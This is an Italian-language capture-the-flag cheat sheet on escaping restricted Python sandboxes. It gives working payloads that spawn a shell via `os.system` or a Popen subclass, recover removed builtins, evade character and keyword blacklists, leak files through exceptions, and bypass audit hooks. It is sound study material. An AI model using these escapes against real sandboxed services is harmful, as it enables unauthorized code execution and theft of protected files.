# MISC — pyjail: evasione da sandbox Python

Keyword per `./search.sh`: pyjail, jail, sandbox, python sandbox, eval, exec, __builtins__, blacklist, escape, sandbox-v1, sandbox-v2, restricted python.

Un servizio ti fa eseguire Python ma filtra input/builtins. Obiettivo: leggere `flag` o aprire una shell aggirando la blacklist. Guarda **cosa filtra** (regex sui caratteri, builtins rimossi, `audit` hook).

## Ricognizione dentro la jail
```python
print(__builtins__)                 # cosa resta
print(dir())                        # nomi disponibili
print(().__class__.__mro__)         # risali a object
```

## Classici escape
```python
# import aggirato
__import__('os').system('sh')
# da una stringa qualsiasi a os:
().__class__.__base__.__subclasses__()         # elenco subclass di object
# trova 'os._wrap_close' o un Popen e usane __init__.__globals__
[c for c in ().__class__.__base__.__subclasses__() if 'Popen' in str(c)][0]('cat flag',shell=True)
# globals di una funzione builtin:
print.__self__.__dict__                        # a volte raggiungi os
# leggere il file senza os:
open('flag').read()
```

## Se filtrano i builtins (`__builtins__` svuotato)
Li recuperi da qualsiasi oggetto:
```python
().__class__.__base__.__subclasses__()[X].__init__.__globals__['__builtins__']
# oppure, in molte versioni:
().__class__.__bases__[0].__subclasses__()
```

## Se filtrano caratteri (niente `_`, `.`, `"`, lettere...)
- `getattr`/`__getattribute__` via stringhe costruite: `getattr(o,'__cl'+'ass__')`.
- `_` vietato → costruisci le stringhe: `chr(95)`, slicing, `().__class__` evitando `_` con `getattr`.
- niente lettere → Python "no-letter" con `[]`, `()`, `+`, `chr`; o f-string/format.
- blacklist di parole → spezzale (`'sy'+'stem'`), case, `exec` di una stringa costruita.
- `print` disattivato → esfiltra via errore (`raise Exception(open('flag').read())`) o tempi/side-channel.

## format string sandbox
Se puoi controllare un `str.format`/f-string su un oggetto: `'{0.__class__}'.format(obj)`, `'{ev.__globals__}'` per raggiungere segreti dal contesto.

## audit hook / seccomp
Se `sys.addaudithook` blocca `os.system`/`subprocess`, prova `os.open`/`os.read` diretti, o leggi `flag` con `open`. Se c'è seccomp (solo `open/read/write`), shellcode/ORW.

## Pratico
Prova prima `open('flag').read()` e `__import__('os').system('cat flag*')`: spesso bastano. Poi scala con le subclass.
